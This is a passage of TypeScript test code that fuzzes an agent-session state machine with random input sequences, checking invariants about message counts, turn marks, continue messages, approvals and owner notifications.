        `${where} said ${JSON.stringify(told)} and left ${after.record.waiting.length} waiting`,
      );
    }
  }
  for (const effect of says) {
    if (effect.what.kind === 'nothing_running' && left > 0)
      fail('dropped', `${left} messages were dropped, and the owner was told that nothing is running`);
    if (effect.what.kind !== 'waiting_dropped') continue;
    if (effect.what.count !== left || left < 1)
      fail('dropped', `${left} messages were dropped, and the word about it counts ${effect.what.count}`);
    if (!effect.durable || effect.mention)
      fail(
        'dropped',
        'the word about messages that were dropped is not kept across a restart, or mentions the owner',
      );
    if (!(input.type === 'stop' && input.reason === 'owner' && atRest))
      fail('dropped', `messages were said to be dropped after ${input.type} in ${before.stage}`);
  }
}

/** The sayings that tell the owner how a turn ended. */
const ENDS_A_TURN: readonly Saying['kind'][] = [
  'answer',
  'no_answer',
  'turn_failed',
  'stopped',
  'agent_died',
];

/** The stages that have no turn. */
const WITHOUT_A_TURN: readonly Stage[] = ['queued', 'opening', 'idle', 'dormant', 'failed'];

/**
 * How the mark of an open turn (`record.turnOpen`) came and went with one input, as the model
 * beside the state has it. A turn begins where the state has a turn it did not have, or one in
 * place of the turn that ended with the same input. The owner is told how a turn ended with one
 * of the five words. Where neither happens and the session comes to rest, nothing is said: the
 * thread is gone. An agent that ended in the middle of a turn has died, and that is a word.
 */
function turnOf(step: Step): {
  began: 'handed over' | 'begun by the agent' | 'behind the turn before' | undefined;
  told: Saying['kind'][];
  silent: 'the thread is gone' | undefined;
} {
  const { input, before, after, effects } = step;
  const ended = of(effects, 'activity_done').some((effect) => effect.finished !== undefined);
  const turnBegan = after.turn !== undefined && (before.turn === undefined || ended);
  const told = of(effects, 'say')
    .map((effect) => effect.what.kind)
    .filter((kind) => ENDS_A_TURN.includes(kind));
  const rests = after.stage === 'dormant' || after.stage === 'failed';
  const agentEnded = input.type === 'agent_ended' && rests && told.length === 0;
  return {
    began: !turnBegan
      ? undefined
      : ended
        ? 'behind the turn before'
        : of(effects, 'agent_send').length > 0
          ? 'handed over'
          : 'begun by the agent',
    told,
    silent: agentEnded && before.stopping?.reason === 'thread_gone' ? 'the thread is gone' : undefined,
  };
}

/**
 * The record says that a turn is open exactly while the owner is owed the end of one: from the
 * input that begins a turn to the one that tells the owner how it ended, and never in a session
 * at rest. The mark is true or absent, and no stage without a turn has it. Where it goes, the
 * same input said one of the words that end a turn, or brought the session to rest in a thread
 * that is gone, where nothing is said.
 */
function misowed(world: World, step: Step, fail: (property: Property, problem: string) => void): void {
  const { input, before, after } = step;
  const { began, told, silent } = turnOf(step);
  const rests = after.stage === 'dormant' || after.stage === 'failed';
  const where = `${input.type} in ${before.stage}`;
  if (told.length > 0 || rests) world.turnOwed = false;
  // A turn that begins behind the word about the one before is owed from here on.
  if (began !== undefined) world.turnOwed = true;
  const mark = after.record.turnOpen;
  if ('turnOpen' in after.record && mark !== true)
    fail('turns', `the mark of an open turn is ${String(mark)}, neither true nor absent (${where})`);
  if ((mark === true) !== world.turnOwed) {
    const says = mark === true ? 'says' : 'does not say';
    const owed = world.turnOwed ? 'owed' : 'not owed';
    fail('turns', `the record ${says} that a turn is open, and the end of one is ${owed} (${where})`);
  }
  if (mark !== undefined && WITHOUT_A_TURN.includes(after.stage))
    fail('turns', `the record says that a turn is open in ${after.stage}, which has none (${where})`);
  if (before.record.turnOpen === true && mark !== true && told.length === 0 && silent === undefined)
    fail('turns', `the mark of an open turn went without a word (${where})`);
}

/** Whether a turn ended by itself: it completed, failed or reached a limit of the agent. */
function byItself(outcome: unknown): boolean {
  return outcome === 'completed' || outcome === 'failed' || outcome === 'limit';
}

/**
 * What a stop and a death take with them is said when the agent has ended, as the model beside
 * the state counts it.
 *
 * The waiting messages of the owner that stops of the owner took back while the session was on
 * its way to an agent, or its agent was closing: `stopped` names them all (`dropped`), whatever
 * the reason of the stop is by then, and `cancelled_before_start` all but the first. So does
 * `agent_died`, where the agent had died before the stop came: the death is the word that is
 * said then. The continue message goes with them and is not counted.
 *
 * The messages that were handed to the agent while a turn ran, after the one that began it (the
 * later messages of a hand-over are among them): a turn that nothing stops and that ends by
 * itself took them or announces them, and the count starts again. A turn that is cut leaves it open, and `stopped` and `agent_died` name them
 * (`unread`). A turn that is being stopped was cut however it ends, also where it ends by itself
 * all the same: the interrupt drops what the agent had not taken in, and no end tells.
 *
 * A stop of the owner says `cancelled_before_start` exactly where nothing is left to continue:
 * it cut no turn, no message stays behind, and the record knows no conversation.
 */
function mistaken(world: World, step: Step, fail: (property: Property, problem: string) => void): void {
  const { input, before, after, effects } = step;
  const where = `${input.type} in ${before.stage}`;
  const onItsWay = before.stage === 'queued' || before.stage === 'opening' || before.stage === 'closing';
  if (input.type === 'stop' && input.reason === 'owner' && onItsWay) {
    world.ownerStopped = true;
    world.taken += owned(before.record.waiting).length;
  }
  const stops = input.type === 'stop' || input.type === 'thread_gone' || input.type === 'timer';
  if (stops && before.turn !== undefined && before.stage !== 'closing' && after.stage === 'closing') {
    world.cut = true;
  }
  // A turn begins. The first message of a hand-over begins it, and the others reach the agent
  // while it runs; a turn the agent begins by itself was handed nothing.
  if (before.turn === undefined && after.turn !== undefined) {
    world.handed = Math.max(0, of(effects, 'agent_send').length - 1);
    world.behindFirst = world.handed;
  }
  const brings = input.type === 'begin' || input.type === 'message';
  if (brings && before.stage === 'running' && of(effects, 'agent_send').length > 0) world.handed += 1;
  // Only a turn that no stop had found in progress took what it was handed, or announces it.
  const endsTurn = input.type === 'agent' && input.event?.type === 'turn_end' && before.turn !== undefined;
  if (endsTurn && before.stage !== 'closing') {
    world.handed = 0;
    world.behindFirst = 0;
  }

  const nothingLeft =
    !world.cut &&
    after.record.agentSessionId === undefined &&
    (after.record.waiting.length === 0 || after.stage === 'queued');
  for (const effect of of(effects, 'say')) {
    const what = effect.what;
    if ((what.kind === 'stopped' || what.kind === 'agent_died') && what.unread !== world.handed) {
      fail(
        'unread',
        `${what.kind} names ${what.unread} messages the agent may not have read, and the turn that was cut had been handed ${world.handed} (${where})`,
      );
    }
    if ((what.kind === 'stopped' || what.kind === 'agent_died') && what.dropped !== world.taken) {
      fail(
        'taken',
        `${what.kind} names ${what.dropped} messages as dropped, and the owner took back ${world.taken} (${where})`,
      );
    }
    if (what.kind === 'cancelled_before_start') {
      if (what.dropped !== Math.max(0, world.taken - 1)) {
        fail(
          'taken',
          `a task was cancelled with ${what.dropped} other messages, and the owner took back ${world.taken} in all (${where})`,
        );
      }
      if (!world.ownerStopped || !nothingLeft) {
        fail('unbegun', `a task was said to be cancelled before it began where it was not (${where})`);
      }
    }
    if (what.kind === 'stopped' && what.reason === 'owner' && nothingLeft) {
      fail(
        'unbegun',
        `a stop of the owner that left nothing to continue said that the task stopped (${where})`,
      );
    }
  }
  if (after.agent === 'none') {
    world.ownerStopped = false;
    world.taken = 0;
    world.cut = false;
    world.handed = 0;
  }
}

/** Whether a message says what the continue button sends. No message of a generated sequence has its text. */
function saysContinue(waits: OwnerMessage): boolean {
  return waits.text === CONTINUE_TEXT;
}

/**
 * A continue that has nothing to continue starts nothing. Where the record knows no conversation
 * and no message waits, a continue for an agent that is idle, for a session at rest and for one
 * whose agent closes says so and does nothing else, on any day: the word is its only effect,
 * nothing waits afterwards and the stage is what it was. The word is said nowhere else, is not
 * kept across a restart and mentions nobody. So the continue message is made only by a continue,
 * and only for a session whose record knows a conversation at that moment. It is the one message
 * that carries the mark: every message that waits or is handed to an agent carries the mark
 * exactly when it says what the continue button sends.
 */
function uncontinued(step: Step, fail: (property: Property, problem: string) => void): void {
  const { input, before, after, effects } = step;
  const where = `${input.type} in ${before.stage}`;
  const acts = before.stage === 'idle' || before.stage === 'dormant' || before.stage === 'closing';
  const nothing = before.record.agentSessionId === undefined && before.record.waiting.length === 0;
  const said = of(effects, 'say').filter((effect) => effect.what.kind === 'nothing_to_continue');
  if (input.type === 'resume' && acts && nothing) {
    if (said.length !== 1 || effects.length !== 1)
      fail(
        'continued',
        `a continue that has nothing to continue had the effects ${words(effects)} (${where})`,
      );
    if (said.some((effect) => effect.durable || effect.mention))
      fail('continued', `the word about nothing to continue is kept or mentions the owner (${where})`);
    if (after.stage !== before.stage || after.record.waiting.length > 0 || after.turn !== before.turn)
      fail('continued', `a continue that has nothing to continue started something (${where})`);
  } else if (said.length > 0) {
    fail('continued', `nothing to continue was said where there is something, or no continue (${where})`);
  }
  const waited = new Set(before.record.waiting.map((waits) => waits.id));
  const held = [...after.record.waiting, ...of(effects, 'agent_send').map((effect) => effect.message)];
  const made = held.filter((waits) => marked(waits) && !waited.has(waits.id));
  if (made.length > 0 && !(input.type === 'resume' && before.record.agentSessionId !== undefined)) {
    fail(
      'continued',
      `the message of the continue button was made with no conversation to continue (${where})`,
    );
  }
  if (held.some((waits) => marked(waits) !== saysContinue(waits)))
    fail(
      'continued',
      `a message carries the mark of the continue message and is not it, or the other way (${where})`,
    );
}

/**
 * The continue message is never all an agent is told of a task. What this checks, input by
 * input: where the `agent_send` effects of one input hand over the continue message (it is then
 * the first of them, and often the only one), the agent they go to goes on with a conversation
 * the record knows. For an agent that has just opened (the input is `opened`), that means: the
 * `agent_open` effect that opened it named an agent session id to resume, which the model notes
 * when that effect is given. For an agent that was open before the input (a `resume` for an idle
 * agent), it means: the record knew an agent session id before the input.
 */
function unresumed(world: World, step: Step, fail: (property: Property, problem: string) => void): void {
  const { input, before, effects } = step;
  for (const effect of of(effects, 'agent_open')) world.resumes = effect.resume !== undefined;
  const handed = of(effects, 'agent_send').map((effect) => effect.message);
  const place = handed.findIndex(marked);
  if (place === -1) return;
  const where = `${input.type} in ${before.stage}`;
  if (place !== 0) fail('resumed', `the continue message was handed over behind another message (${where})`);
  const goesOn =
    input.type === 'opened' ? world.resumes === true : before.record.agentSessionId !== undefined;
  if (!goesOn) {
    const alone = handed.length === 1 ? 'and nothing else' : `and ${handed.length - 1} other messages`;
    fail(
      'resumed',
      `an agent that resumes no conversation was handed the continue message ${alone} (${where})`,
    );
  }
}

/**
 * A word that tells the owner of messages the session keeps for later counts exactly the
 * messages of the owner that stay behind it, which leaves the continue message out, and is kept
 * across a restart wherever it counts at least one: a message that has its receipt and waits is
 * never left without the word that says so. Where the session goes on with what waits by
 * itself, after a stop and after a death, nothing stays behind and the word counts none.
 * `cannot_continue` is kept for nothing else. (The cap of the day has its numbers checked by
 * `miscounted`.)
 */
function unkept(step: Step, fail: (property: Property, problem: string) => void): void {
  const { input, before, after, effects } = step;
  const where = `${input.type} in ${before.stage}`;
  for (const effect of of(effects, 'say')) {
    const what = effect.what;
    if (!('undelivered' in what)) continue;
    // A stop and a death after which the session goes on with what waits by itself leave nothing behind.
    const goesOn = (what.kind === 'stopped' || what.kind === 'agent_died') && after.stage === 'queued';
    const behind = goesOn ? 0 : owned(after.record.waiting).length;
    if (what.undelivered !== behind) {
      fail('kept', `${what.kind} counts ${what.undelivered} messages, and ${behind} stay behind (${where})`);
    }
    if (what.undelivered >= 1 && !effect.durable) {
      fail('kept', `${what.kind} names messages that are kept and is not kept across a restart (${where})`);
    }
    if (what.kind === 'cannot_continue' && effect.durable !== what.undelivered >= 1) {
      fail('kept', `cannot_continue is kept across a restart with no message to keep it for (${where})`);
    }
  }
}

/**
 * A session that comes to rest in a thread that is gone keeps no message: nobody could be told
 * that it waits, and a record that holds one is never removed.
 */
function lingering(step: Step, fail: (property: Property, problem: string) => void): void {
  const { input, before, after } = step;
  const gone =
    input.type === 'thread_gone' ||
    (input.type === 'stop' && input.reason === 'thread_gone') ||
    before.stopping?.reason === 'thread_gone';
  const rests = after.stage === 'dormant' || after.stage === 'failed';
  if (gone && rests && after.record.waiting.length > 0) {
    fail(
      'gone',
      `${after.record.waiting.length} messages wait in a session at rest whose thread is gone (${input.type} in ${before.stage})`,
    );
  }
}

/**
 * How an agent came to end, as far as that decides what becomes of the messages that wait: by
 * dying or not, with or without a start afresh of the owner for it, and with what else keeps
 * them behind.
 */
function endOf(world: World, before: SessionState): { died: boolean; keeps: boolean; how: string } {
  const reason = before.stopping?.reason;
  // An agent that ends in the middle of a turn that nothing had stopped has died as well.
  const died = before.died !== undefined || (before.turn !== undefined && before.stopping === undefined);
  const also =
    reason === 'thread_gone'
      ? ', a thread that is gone'
      : reason === 'shutdown'
        ? ', a shutdown'
        : before.capped === true
          ? ', the cap of the day'
          : '';
  return {
    died,
    keeps: (died && !world.afresh) || also !== '',
    how: `${died ? 'a death' : 'no death'}${world.afresh ? ', a start afresh' : ''}${also}`,
  };
}

/**
 * When its agent has ended, a session goes on by itself exactly where messages wait and nothing
 * keeps them behind for the owner: no shutdown, no thread that is gone, no cap of the day that
 * closed the agent, and no death of the agent. A death keeps nothing behind where the owner
 * started afresh while that agent was closing, or closed it by starting afresh: that is the
 * owner's word to go on. The start afresh is what the model beside the state remembers; the
 * rest is what the state held when the agent ended.
 */
function stranded(world: World, step: Step, fail: (property: Property, problem: string) => void): void {
  const { input, before, after, effects } = step;
  // The agent before has ended: what the owner said while it closed was said of that agent.
  if (before.agent === 'none') world.afresh = false;
  if (input.type === 'fresh' && (before.stage === 'idle' || before.stage === 'closing')) world.afresh = true;
  if (input.type !== 'agent_ended' || (before.agent !== 'open' && before.agent !== 'closing')) return;
  const { keeps, how } = endOf(world, before);
  const goesOn = before.record.waiting.length > 0 && !keeps;
  const asks = of(effects, 'slot_request').length > 0;
  if (asks !== goesOn || (after.stage === 'queued') !== goesOn) {
    const does = asks ? 'asks for a slot' : 'asks for no slot';
    const waits = before.record.waiting.length;
    fail('onward', `after ${how} with ${waits} messages waiting the session ${does} and is ${after.stage}`);
  }
}

/**
 * A session at rest that is told that its project is gone keeps no message: everything that
 * waited goes, and one word says how many messages of the owner went. That word is all the
 * input does: no slot is asked for, no agent is opened and nothing is sent, and the stage, the
 * conversation and the mode are what they were. The word is kept across a restart exactly where
 * it counts at least one message, and mentions nobody. It is said for nothing else: a session
 * that is not at rest is told nothing, and what waits in it goes on waiting.
 */
function forsaken(step: Step, fail: (property: Property, problem: string) => void): void {
  const { input, before, after, effects } = step;
  const where = `${input.type} in ${before.stage}`;
  const said = of(effects, 'say').flatMap((effect) =>
    effect.what.kind === 'project_gone' ? [{ ...effect, what: effect.what }] : [],
  );
  if (!toldProjectGone(step)) {
    if (said.length > 0) fail('project', `a project was said to be gone after ${where}`);
    if (input.type !== 'project_gone') return;
    const waits = (state: SessionState): string => state.record.waiting.map((message) => message.id).join();
    if (of(effects, 'say').length > 0 || waits(after) !== waits(before) || after.stage !== before.stage)
      fail(
        'project',
        `a session that is not at rest was changed by the word that its project is gone (${where})`,
      );
    return;
  }
  const waited = owned(before.record.waiting).length;
  const [word, ...more] = said;
  if (word === undefined || more.length > 0 || effects.length !== 1) {
    fail('project', `a project that is gone had the effects ${words(effects)} (${where})`);
    return;
  }
  if (word.what.dropped !== waited)
    fail(
      'project',
      `${waited} messages of the owner waited, and the word counts ${word.what.dropped} (${where})`,
    );
  if (after.record.waiting.length > 0)
    fail('project', `${after.record.waiting.length} messages wait on after the word (${where})`);
  if (word.durable !== waited > 0 || word.mention) {
    const kept = word.durable ? 'kept across a restart' : 'not kept across a restart';
    const pinged = word.mention ? ', and mentions the owner' : '';
    fail('project', `the word about ${waited} messages is ${kept}${pinged} (${where})`);
  }
  const same =
    after.stage === before.stage &&
    after.record.agentSessionId === before.record.agentSessionId &&
    after.record.mode === before.record.mode;
  if (!same) fail('project', `the stage, the conversation or the mode changed with the word (${where})`);
}

/**
 * The control card shows the mode the session has. It is drawn with the mode of the moment
 * where it is said and where it is redrawn, so whenever the record knows the place of the card,
 * the mode it was last drawn with is the mode of the record: no input changes the mode of a
 * card that stands without drawing it again, and a card that was on its way is drawn again
 * when its place is told. And a `set_mode` that names a mode draws the card again wherever its
 * place is known, whether or not the mode changes: that is what puts a card right that shows
 * another mode than the session has.
 */
function misdrawn(world: World, step: Step, fail: (property: Property, problem: string) => void): void {
  const { input, before, after, effects } = step;
  const where = `${input.type} in ${before.stage}`;
  const redrawn = of(effects, 'redraw_control').length;
  const said = of(effects, 'say').some((effect) => effect.what.kind === 'control');
  if (said || redrawn > 0) world.shown = after.record.mode;
  if (after.record.controlTs !== undefined && world.shown !== after.record.mode) {
    fail('header', `the control card shows ${world.shown}, and the mode is ${after.record.mode} (${where})`);
  }
  const names = input.type === 'set_mode' && (input.mode === 'ask' || input.mode === 'auto');
  if (names && redrawn !== (before.record.controlTs === undefined ? 0 : 1)) {
    const placed = before.record.controlTs === undefined ? 'has no place' : 'stands in the thread';
    fail('header', `a set_mode drew the control card ${redrawn} times where the card ${placed} (${where})`);
  }
}

/** What one input of a generated sequence has to answer for, beyond what every play checks. */
function audit(
  world: World,
  step: Step,
  judgedNow: readonly Judgement[],
  fail: (property: Property, problem: string) => void,
): void {
  const { play } = world;
  const { input, before, effects } = step;
  unheard(world, step, fail);
  unaccounted(world, step, fail);
  miscounted(step, fail);
  unwithdrawn(world, step, fail);
  misruled(step, fail);
  unanswered(world, step, fail);
  passedOver(step, fail);
  misowed(world, step, fail);
  mistaken(world, step, fail);
  uncontinued(step, fail);
  unresumed(world, step, fail);
  unkept(step, fail);
  lingering(step, fail);
  forsaken(step, fail);
  stranded(world, step, fail);
  misdrawn(world, step, fail);
  for (const effect of of(effects, 'log')) {
    if (JSON.stringify(effect).includes(MARK))
      fail('logs', `a log line quotes text that came in: ${JSON.stringify(effect)}`);
  }
  for (const judgement of judgedNow) {
    if (judgement.mode === 'auto' && !play.autoAvailable)
      fail('judge', 'the policy was asked under auto where there is no automatic mode');
  }
  if (input.type === 'permission' && typeof input.callId === 'string')
    world.asked.set(input.callId, input.request);
  for (const permit of of(effects, 'permit')) {
    if (!world.asked.has(permit.callId))
      fail('answered', `a permit for ${permit.callId}, which nobody asked`);
    world.answered.set(permit.callId, (world.answered.get(permit.callId) ?? 0) + 1);
    const open = before.approvals.find((approval) => approval.callId === permit.callId);
    if (open !== undefined) {
      const stored = effects.findIndex(
        (effect) =>
          effect.type === 'put_approval' &&
          effect.record.id === open.record.id &&
          effect.record.state !== 'pending',
      );
      if (stored === -1 || stored > effects.indexOf(permit))
        fail('stored first', 'the agent heard of a decision before it was stored');
    }
    if (permit.decision.allow) {
      const problem = unjustified(world, permit, step, judgedNow);
      if (problem !== undefined) fail('allows', problem);
    } else if (typeof permit.decision.message !== 'string' || permit.decision.message.trim() === '') {
      fail('answered', 'a denial without words');
    }
  }
  // Every call is answered once, or its approval is still open: never both and never neither.
  const openCalls = new Set(play.state.approvals.map((approval) => approval.callId));
  for (const callId of world.asked.keys()) {
    const times = world.answered.get(callId) ?? 0;
    if (times !== (openCalls.has(callId) ? 0 : 1))
      fail('answered', `call ${callId} was answered ${times} times`);
  }
  if (
    input.type === 'agent_ended' &&
    before.agent !== 'none' &&
    before.agent !== 'opening' &&
    openCalls.size > 0
  ) {
    fail('answered', 'a call is still unanswered when the agent has ended');
  }
  for (const approval of play.state.approvals) {
    if (!world.approvals.includes(approval.record.id)) world.approvals.push(approval.record.id);
  }
}

const SEQUENCES = 4000;
const INPUTS_PER_SEQUENCE = 80;

/** What all the sequences together got to see, so that a generator that tests nothing does not pass. */
type Seen = {
  stages: Set<Stage>;
  effects: Set<SessionEffect['type']>;
  sayings: Set<Saying['kind']>;
  decided: Set<ApprovalState>;
  /** The states of the decided records that name a rule. */
  ruled: Set<ApprovalState>;
  /**
   * How the cap of the day was said: whether somebody had asked, whether messages were kept, and
   * whether the word is kept across a restart.
   */
  capped: Set<string>;
  /** Where a message of the owner was kept because the cap of the day was used up: the input and the stage. */
  held: Set<string>;
  /** What the owner took back: the message a task began with or another, and what went with it. */
  retracted: Set<string>;
  /** How many messages reached an agent in a session whose owner had taken the start of a task back before. */
  afterWithdrawal: number;
  /** Where a stop of the owner found a session at rest: the stage, and whether messages waited in it. */
  stoppedAtRest: Set<string>;
  /**
   * What became of the mark of an open turn: how the turn began, with which word or on which
   * silent way to rest the mark went, and what a record reads like that is stored as `idle`
   * while the end of a turn is owed.
   */
  marks: Set<string>;
  /**
   * What a stop and a death took with them, as their words said it: messages that were dropped,
   * messages that may be unread, a task that had not begun. Beside it, whether the word about a
   * conversation that is lost was kept across a restart, and where a thread that is gone met a
   * message that waited.
   */
  taken: Set<string>;
  /**
   * Where a continue found nothing to continue: the stage, and whether the cap of the day was
   * used up. Beside it, how often a continue that had something to continue went on with it.
   */
  nothing: Set<string>;
  continued: number;
  /**
   * What became of the continue message: how often an agent was handed it alone, and with
   * messages of the owner behind it; where it went without being handed over, and with what;
   * and the words that named a number of messages while it waited, or as it went.
   */
  handedAlone: number;
  handedAhead: number;
  went: Set<string>;
  uncounted: Set<string>;
  ended: Set<string>;
  /**
   * How an agent came to end and what became of the session: by dying or not, with or without
   * a start afresh of the owner for it, with what else keeps messages behind, whether messages
   * waited, and the stage afterwards.
   */
  left: Set<string>;
  /**
   * Where the owner asked for a mode and the mode stayed as it is: for the mode the session has
   * or for automatic mode where there is none, and with or without a control card to redraw.
   */
  asked: Set<string>;
  /**
   * Where a session was told that its project is gone: at rest, by its stage and by what waited
   * in it (messages of the owner, the continue message alone, nothing), or not at rest.
   */
  forsaken: Set<string>;
  inputs: number;
};

/**
 * What one input showed of the cap of the day, of what the owner takes back, of a continue and
 * of the mark of an open turn.
 */
function witnessed(seen: Seen, world: World, step: Step): void {
  const { input, before, after, effects } = step;
  if (
    input.type === 'stop' &&
    input.reason === 'owner' &&
    (before.stage === 'dormant' || before.stage === 'failed')
  ) {
    const waits = before.record.waiting;
    const what =
      owned(waits).length > 0 ? 'messages' : waits.length > 0 ? 'the continue message alone' : 'nothing';
    seen.stoppedAtRest.add(`${before.stage}, ${what} waiting`);
  }
  if (input.type === 'project_gone') {
    const waits = before.record.waiting;
    const what =
      owned(waits).length > 0 ? 'messages' : waits.length > 0 ? 'the continue message alone' : 'nothing';
    seen.forsaken.add(toldProjectGone(step) ? `${before.stage}, ${what} waiting` : 'not at rest');
  }
  const { began, told, silent } = turnOf(step);
  if (began !== undefined) seen.marks.add(`set: ${began}`);
  if (before.record.turnOpen === true) {
    for (const kind of told)
      seen.marks.add(`removed with ${kind}${began === undefined ? '' : ', and set again'}`);
    if (silent !== undefined) seen.marks.add(`removed without a word: ${silent}`);
  }
  if (after.record.phase === 'idle' && after.record.turnOpen === true) {
    const turn = after.turn === undefined ? 'the turn over' : 'the turn in progress';
    const place = after.record.activityTs === undefined ? 'no place' : 'the place';
    seen.marks.add(`stored as idle with a turn open: ${turn}, ${place} of an activity message`);
  }
  const capSaid = of(effects, 'say').some((effect) => effect.what.kind === 'daily_cap');
  if (capSaid && (input.type === 'begin' || input.type === 'message')) {
    seen.held.add(`${input.type} in ${before.stage}`);
  }
  const retracted = input.type === 'retract' ? retractedBy(before.record.waiting, input.messageId) : [];
  if (retracted.length > 0 && !beganWith(retracted)) seen.retracted.add('another message');
  if (beganWith(retracted)) {
    const alone = before.record.waiting.length === retracted.length;
    seen.retracted.add(`the first message ${alone ? 'alone' : 'with others'}, in ${before.stage}`);
    if (before.record.mode === 'auto') seen.retracted.add('the first message of a task in automatic mode');
  }
  if (world.withdrawn.size > 0) seen.afterWithdrawal += of(effects, 'agent_send').length;
  for (const effect of of(effects, 'say')) {
    const what = effect.what;
    if (what.kind === 'stopped') {
      if (what.dropped > 0) seen.taken.add(`stopped for ${what.reason}, with messages dropped`);
      if (what.unread > 0) seen.taken.add(`stopped for ${what.reason}, with messages unread`);
      // The one thing a shutdown says of a session whose turn it did not cut and in which nothing waits.
      const quiet = before.stopping?.cutTurn === false && after.record.waiting.length === 0;
      if (what.reason === 'shutdown' && what.dropped > 0 && quiet)
        seen.taken.add(`a shutdown that cut no turn and left nothing waiting, when ${input.type}`);
    }
    if ((what.kind === 'stopped' || what.kind === 'agent_died') && world.behindFirst > 0) {
      // The messages behind the first of a hand-over are named with the ones that came later.
      const named = what.unread === world.behindFirst ? 'they alone' : 'they and later ones';
      seen.taken.add(`a turn that began with several messages was cut, ${named} unread`);
    }
    if (what.kind === 'cancelled_before_start') {
      const others = what.dropped > 0 ? 'with other messages' : 'alone';
      seen.taken.add(`cancelled before the start ${others}, when ${input.type} in ${before.stage}`);
    }
    if (what.kind === 'agent_died') {
      const how = before.died === undefined ? 'without a fatal event' : 'after a fatal event';
      seen.taken.add(`died ${how}${what.unread > 0 ? ', with messages unread' : ''}`);
      if (what.dropped > 0) seen.taken.add(`died ${how}, with messages dropped`);
    }
    if (what.kind === 'cannot_continue') {
      seen.taken.add(`cannot continue, ${effect.durable ? 'durable' : 'not durable'}`);
    }
    if (what.kind === 'nothing_to_continue') {
      const { tokensToday, limits } = world.play;
      const day = tokensToday < limits.dailyTokenCap ? 'a day like any other' : 'a day whose cap is used up';
      seen.nothing.add(`${before.stage}, on ${day}`);
    }
  }
  if (input.type === 'agent_ended' && (before.agent === 'open' || before.agent === 'closing')) {
    const waits = before.record.waiting.length > 0 ? 'messages waiting' : 'nothing waiting';
    seen.left.add(`${endOf(world, before).how}, ${waits}: ${after.stage}`);
  }
  const names = input.type === 'set_mode' && (input.mode === 'ask' || input.mode === 'auto');
  if (names && after.record.mode === before.record.mode) {
    const why =
      before.record.mode === input.mode ? 'the mode the session has' : 'automatic mode where there is none';
    const card = before.record.controlTs === undefined ? 'no control card' : 'a control card';
    seen.asked.add(`${why}, ${card}`);
  }
  // A continue that goes on: it asks for a slot, hands something over, or leaves its message waiting.
  if (input.type === 'resume') {
    const goesOn =
      of(effects, 'slot_request').length > 0 ||
      of(effects, 'agent_send').length > 0 ||
      after.record.waiting.length > before.record.waiting.length;
    if (goesOn) seen.continued += 1;
  }
  // The continue message: handed to an agent, or gone another way, and the numbers said beside it.
  const handedOver = of(effects, 'agent_send').map((effect) => effect.message);
  if (handedOver.some(marked)) {
    if (handedOver.length === 1) seen.handedAlone += 1;
    else seen.handedAhead += 1;
  } else if (before.record.waiting.some(marked) && !after.record.waiting.some(marked)) {
    const how = forgetsConversation(step)
      ? 'with the conversation the owner dropped'
      : losesConversation(step)
        ? 'with the conversation a death lost'
        : input.type === 'stop' && input.reason === 'owner'
          ? 'with a stop of the owner'
          : input.type === 'retract'
            ? 'with a retraction'
            : input.type === 'project_gone'
              ? 'with a project that is gone'
              : 'with a thread that is gone';
    seen.went.add(`${how}, in ${before.stage}`);
    for (const effect of of(effects, 'say')) seen.uncounted.add(`${effect.what.kind}, as it went ${how}`);
  }
  if (after.record.waiting.some(marked)) {
    for (const effect of of(effects, 'say')) {
      const { what } = effect;
      if (!('undelivered' in what) && what.kind !== 'daily_cap') continue;
      const alone = owned(after.record.waiting).length === 0 ? 'alone' : 'with messages of the owner';
      seen.uncounted.add(`${what.kind}, while it waits ${alone}`);
    }
  }
  const turnEnd = input.type === 'agent' && input.event?.type === 'turn_end' ? input.event : undefined;
  if (turnEnd !== undefined && before.stage === 'closing' && (before.turn?.handed ?? 0) > 0) {
    const how = !byItself(turnEnd.outcome)
      ? 'was ended by the interrupt'
      : turnEnd.more === true
        ? 'ended by itself and announced another turn'
        : 'ended by itself and announced no other turn';
    seen.taken.add(`a turn that had been handed messages was being stopped and ${how}`);
  }
  if (
    input.type === 'open_failed' &&
    before.stopping?.reason === 'thread_gone' &&
    before.record.waiting.length > 0
  ) {
    seen.taken.add('an open failed in a thread that is gone, with a message waiting');
  }
  // The words about the turn are said: what its hand-over brought is done with.
  if (after.agent === 'none') world.behindFirst = 0;
}

/** Play every sequence once and collect the first failure of every property, and what was seen. */
function playSequences(): { failures: Map<Property, string>; seen: Seen } {
  const failures = new Map<Property, string>();
  const seen: Seen = {
    stages: new Set(),
    effects: new Set(),
    sayings: new Set(),
    decided: new Set(),
    ruled: new Set(),
    capped: new Set(),
    held: new Set(),
    retracted: new Set(),
    afterWithdrawal: 0,
    stoppedAtRest: new Set(),
    marks: new Set(),
    taken: new Set(),
    nothing: new Set(),
    continued: 0,
    handedAlone: 0,
    handedAhead: 0,
    went: new Set(),
    uncounted: new Set(),
    ended: new Set(),
    left: new Set(),
    asked: new Set(),
    forsaken: new Set(),
    inputs: 0,
  };
  for (let seed = 1; seed <= SEQUENCES; seed += 1) {
    const world = worldOf(seed);
    const { play, roll } = world;
    const fail = (property: Property, problem: string): void => {
      if (failures.has(property)) return;
      const trail = play.steps
        .slice(-8)
        .map((step) => `${step.input?.type} in ${step.before.stage}`)
        .join(', ');
      failures.set(property, `seed ${seed}, input ${play.steps.length}: ${problem} (after: ${trail})`);
    };
    play.report = fail;
    const apply = (input: SessionInput): void => {
      const judgedFrom = play.judged.length;
      try {
        play.send(input);
      } catch (error) {
        fail('total', `reduce threw: ${error instanceof Error ? error.message : String(error)}`);
        return;
      }
      const step = play.steps.at(-1);
      if (step === undefined) return;
      audit(world, step, play.judged.slice(judgedFrom), fail);
      witnessed(seen, world, step);
      seen.inputs += 1;
      seen.stages.add(play.stage);
      for (const effect of step.effects) {
        seen.effects.add(effect.type);
        if (effect.type === 'say') seen.sayings.add(effect.what.kind);
        if (effect.type === 'say' && effect.what.kind === 'daily_cap') {
          const asked = effect.mention ? 'unasked' : 'asked';
          const kept = effect.what.kept > 0 ? 'some' : 'none';
          seen.capped.add(`${asked}, ${kept} kept, ${effect.durable ? 'durable' : 'not durable'}`);
        }
        if (effect.type === 'put_approval') seen.decided.add(effect.record.state);
        if (effect.type === 'put_approval' && effect.record.rule !== undefined)
          seen.ruled.add(effect.record.state);
        if (effect.type === 'activity_done')
          seen.ended.add(effect.ended ?? `finished ${effect.finished?.outcome}`);
      }
    };
    for (let count = 0; count < INPUTS_PER_SEQUENCE; count += 1) {
      if (roll.chance(0.3))
        play.pass(roll.pick([1, 500, 20 * SECOND, 3 * MINUTE, 45 * MINUTE, 3 * 60 * MINUTE]));
